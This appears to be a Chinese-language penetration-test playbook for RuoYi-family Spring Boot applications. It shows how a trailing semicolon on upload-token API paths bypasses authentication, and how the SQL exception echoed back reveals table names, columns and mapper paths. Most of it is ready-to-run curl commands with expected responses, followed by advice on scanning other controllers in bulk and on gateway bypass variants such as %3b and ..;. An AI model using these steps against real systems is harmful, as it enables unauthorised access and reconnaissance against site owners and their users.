# RuoYi 上传凭证接口分号绕过 + SQL 异常回显

## 前置条件
- 目标为 RuoYi-Vue-Plus / 若依系 Spring Boot 应用，存在 /api/v1/upload/token 一类接口。
- 无需 Token、无需登录。
- 本机有代理时 `--noproxy '*'`；证书不匹配加 `-k`。

## 步骤
1) 基线对照（应 401）：
```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/api/v1/upload/token' \
  -H 'Content-Type: application/json' -d '{"fileName":"probe.png"}'
# → 401 {"code":401,"msg":"认证失败，无法访问系统资源"}
```
2) 路径末段加分号再打（绕过鉴权）：
```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/api/v1/upload/token;' \
  -H 'Content-Type: application/json' -d '{"fileName":"poc_20261114.png"}'
```
3) 判据：HTTP 200，JSON `code:500`，msg 中出现：
- `java.sql.SQLException: Field 'user_id' doesn't have a default value`
- `### The error may exist in com/ruoyi/....mapper.CosUploadRecordsMapper.java`
- `### SQL: INSERT INTO cos_upload_records ( id, file_name, original_name, file_suffix, url, expire_at, created_at ) VALUES (?,?,?,?,?,?,?)`
- 列名清单直接给出表结构 → 记录表名、列名、Mapper 全路径。

4) 同族入口（同样直达，按需测）：
```
POST /api/v1/upload/multipart/token;   → 同样回显 SQL 异常
POST /api/v1/upload/sha256/token;      → 返回“请先同意版权声明”（业务态，非鉴权）
```
5) 遍历思路：把其他需要登录的 Controller 路径末段加 `;` 或 `;x` 再打，比较 401 与业务响应差异，可批量寻找同类绕过。

## 失败常见原因
- Spring 版本/配置已开启 `UrlPathHelper` 严格分号处理，分号被规范化为原路径 → 仍 401。
- 鉴权在网关（nginx）层按原始路径拦截 → 请求到不了应用，需换 `//`、`%3b`、`..;` 等变体。
- 未传 fileName 不触发 INSERT → 不出现 SQL 异常，但可先看是否返回“缺少参数”证明已进控制器。
- 响应被全局异常处理器改写成通用文案 → 看 HTTP 状态与 data 字段，或改用非法类型触发类型转换异常。

## 影响
匿名者可获得：表名、完整列名、字段约束、ORM Mapper 全路径、框架版本信息；为后续 SQL 注入面判断、表结构拼接与路径遍历提供直接情报；同时暴露鉴权绕过通道，可扩展到其他 Controller。